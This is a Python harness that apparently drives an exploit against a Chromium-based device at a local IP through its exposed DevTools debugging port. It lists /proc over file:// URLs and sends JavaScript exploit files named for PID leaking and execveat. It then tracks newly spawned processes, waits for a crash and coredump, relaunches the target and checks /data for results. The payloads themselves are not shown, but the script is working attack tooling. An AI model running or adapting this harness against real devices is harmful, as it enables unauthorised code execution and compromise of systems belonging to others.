import subprocess, re, time, json
def run(cmd, timeout=20):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json", 3)
def relaunch():
    run('timeout 20 python3 /tmp/cast_relaunch.py >/dev/null 2>&1', 21)
    for _ in range(10):
        time.sleep(1)
        if cdp_alive(): return True
    return False
def list_dir(url, wait=2500):
    out=run(f"timeout 15 node /tmp/list_dir.mjs '{url}' {wait}", 16)
    try:
        return json.loads(out.strip().splitlines()[-1]).get('names',[])
    except Exception:
        return []
def evalpid():
    out=run('timeout 5 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"', 6)
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
print('cdp', cdp_alive())
names=list_dir('file:///proc/')
prev=set(int(n) for n in names if n.isdigit())
P=evalpid()
print('P', P, 'prev_max', max(prev) if prev else None, 'prev_n', len(prev))
t0=time.time()
run('timeout 4 node work/cdp_eval.mjs "$(cat /tmp/exploit_execveat_v.js)" >/dev/null 2>&1', 5)
print('exploit sent', round(time.time()-t0,2), 'cdp', cdp_alive())
time.sleep(0.5)
if not cdp_alive():
    print('relaunching...')
    print('relaunch ok', relaunch(), round(time.time()-t0,2))
names=list_dir('file:///proc/')
pids=set(int(n) for n in names if n.isdigit())
new=sorted(pids-prev)
print('new count', len(new), 'min', new[:5], 'max', new[-5:], 't', round(time.time()-t0,2))
# find largest contiguous-ish block
blocks=[]
if new:
    s=p=new[0]
    for x in new[1:]:
        if x-p<=3: p=x
        else: blocks.append((s,p)); s=p=x
    blocks.append((s,p))
blocks.sort(key=lambda b:b[1]-b[0], reverse=True)
print('blocks', blocks[:5])
if blocks:
    G=blocks[0][0]; W=blocks[0][1]-blocks[0][0]+1
    print('G', G, 'W', W, 'P in window', G<=P<=blocks[0][1])
# wait for crash + coredump
time.sleep(max(0, 34-(time.time()-t0)))
if not cdp_alive(): relaunch()
dnames=list_dir('file:///data/')
print('xp', [n for n in dnames if n.startswith('v-pid-') or n.startswith('w-pid-')])
print('data', dnames)
